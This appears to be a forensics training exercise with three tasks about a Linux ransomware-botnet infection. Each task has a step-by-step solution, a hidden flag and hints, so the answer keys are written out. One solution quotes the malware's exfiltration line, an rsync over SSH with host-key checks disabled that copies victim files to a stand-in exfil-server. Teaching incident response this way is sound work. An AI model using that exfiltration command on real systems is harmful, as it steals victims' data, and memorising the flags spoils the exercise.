### INFO_LEVEL
The victim machine was attacked by the Linux P2P Ransom botnet, a malware that combines ransomware capabilities with botnet functionality. The attackers encrypted some files and left a ransom note behind. Your task is to investigate the attack, understand the malware's behavior, and gather evidence for further analysis.

### ACCESS_LEVEL
- **Entry Host:** victim
- **Username:** cyrano
- **Password:** cyrano
- **Access Method:** SSH

### TRAINING_LEVEL
#### Task Description
The attackers left a ransom note on the victim machine. Read this note and identify the C2 server port number used by the malware.

#### Step-by-Step Solution
1. **Access the victim machine:**
   ```bash
   ssh cyrano@192.168.90.10
   ```
   Enter the password `cyrano` when prompted.

2. **Navigate to the home directory:**
   ```bash
   cd /home/cyrano
   ```

3. **Read the ransom note:**
   ```bash
   cat RANSOM_NOTE.txt
   ```

4. **Identify the C2 server port number:**
   The ransom note contains instructions to connect to the C2 server. Look for the port number in the note. The relevant line is:
   ```
   1. Connect to: c2-server:4443
   ```
   The C2 server port number is `4443`.

#### Hidden Flag
4443

#### Hints
1. **Hint 1:** The ransom note is located in the home directory of the victim machine. Use the `cat` command to read the file.
2. **Hint 2:** Look for the line in the ransom note that mentions connecting to the C2 server. The port number is part of this line.
3. **Hint 3:** The port number is a four-digit number following the colon (`:`) in the C2 server connection instruction.

### TRAINING_LEVEL
#### Task Description
The attacker left a ransomware script describing different steps performed by the ransomware malware. Identify this script.

#### Step-by-Step Solution
1. **Access the victim machine:**
   ```bash
   ssh cyrano@192.168.90.10
   ```
   Enter the password `cyrano` when prompted.

2. **Navigate to the `/tmp` directory:**
   ```bash
   cd /tmp
   ```

3. **List the files in the directory:**
   ```bash
   ls -la
   ```

4. **Identify the ransomware script:**
   Look for a file named `.crypt_agent`. This is the ransomware script left behind by the attacker.

#### Hidden Flag
.crypt_agent

#### Hints
1. **Hint 1:** The ransomware script is likely located in a common temporary directory. Use the `cd` command to navigate to `/tmp`.
2. **Hint 2:** Use the `ls -la` command to list all files in the directory, including hidden files.
3. **Hint 3:** The ransomware script is named `.crypt_agent`. Look for this file in the `/tmp` directory.

### TRAINING_LEVEL
#### Task Description
Analyze the ransomware script identified in the previous step to find the remote destination used to send files to the exfiltration server.

#### Step-by-Step Solution
1. **Access the victim machine:**
   ```bash
   ssh cyrano@192.168.90.10
   ```
   Enter the password `cyrano` when prompted.

2. **Navigate to the `/tmp` directory:**
   ```bash
   cd /tmp
   ```

3. **Read the ransomware script:**
   ```bash
   cat .crypt_agent
   ```

4. **Identify the remote destination:**
   Look for the `_exfil` function in the script. The relevant line is:
   ```
   rsync -az --timeout=10 -e "ssh -o StrictHostKeyChecking=no" "${TARGET}/" exfil-server:/var/exfil/victim/ 2>/dev/null || true
   ```
   The remote destination is `exfil-server:/var/exfil/victim/`.

#### Hidden Flag
exfil-server:/var/exfil/victim/

#### Hints
1. **Hint 1:** The remote destination is specified in the `_exfil` function of the ransomware script. Use the `cat` command to read the script.
2. **Hint 2:** Look for the `rsync` command in the `_exfil` function. The remote destination is the target path following the `rsync` command.
3. **Hint 3:** The remote destination is `exfil-server:/var/exfil/victim/`. This is the path where files are sent during exfiltration.